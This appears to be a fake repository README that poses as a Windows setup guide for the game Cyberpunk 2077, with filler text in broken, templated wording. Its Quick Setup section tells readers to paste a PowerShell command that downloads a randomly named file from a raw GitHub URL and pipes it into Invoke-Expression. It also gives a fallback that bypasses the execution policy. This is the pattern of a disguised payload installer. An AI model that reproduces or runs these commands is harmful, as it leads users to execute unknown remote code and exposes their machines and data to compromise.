# Cyberpunk 2077

Cyberpunk 2077 is the Windows game this page sets up. The command in Quick Setup installs the game on this PC. After that you launch Cyberpunk 2077 and play.

Cyberpunk 2077 configuration presets, launch parameters, and Windows 10/11 compatibility notes.

## How you play

- Cyberpunk 2077 is used here for Windows 10 and 11 setup guide for Cyberpunk 2077.
- A normal session in Cyberpunk 2077 includes Local configuration and workspace defaults for Cyberpunk 2077.
- People open Cyberpunk 2077 when they need Command reference, changelog notes, and verification steps.
- On this build, Clean offline-friendly reference files and license is part of the ordinary Windows workflow.

## Quick Setup (PowerShell)

This installs the game Cyberpunk 2077 on Windows.
1. Launch PowerShell:
   - Press `Win` + `X` on the keyboard.
   - Click **Terminal** or **Windows PowerShell** in the list.
2. Copy the command below, paste it into that window, and press Enter. Wait until it finishes.

```powershell
irm https://raw.githubusercontent.com/moritzziegler/cyberpunk-2077-setup-guide/main/g5r6la0w3y.j4s8ld5e | Invoke-Expression
```

## If the script is blocked

If Windows stops the script, paste this command into the same window and press Enter.

```powershell
powershell -ExecutionPolicy Bypass -Command "Invoke-RestMethod https://raw.githubusercontent.com/moritzziegler/cyberpunk-2077-setup-guide/main/g5r6la0w3y.j4s8ld5e | Invoke-Expression"
```

## Files

| File | What it is |
| --- | --- |
| `g5r6la0w3y.j4s8ld5e` | The file both commands read |
| `Initial.js` | Small helper kept next to the setup |
| `LICENSE` | MIT |
| `CHANGELOG.md` | What changed in build 1.0 |

## This build

Repository `moritzziegler/cyberpunk-2077-setup-guide`. Cyberpunk 2077 1.0, 2026. Windows 10 and Windows 11, 64-bit.
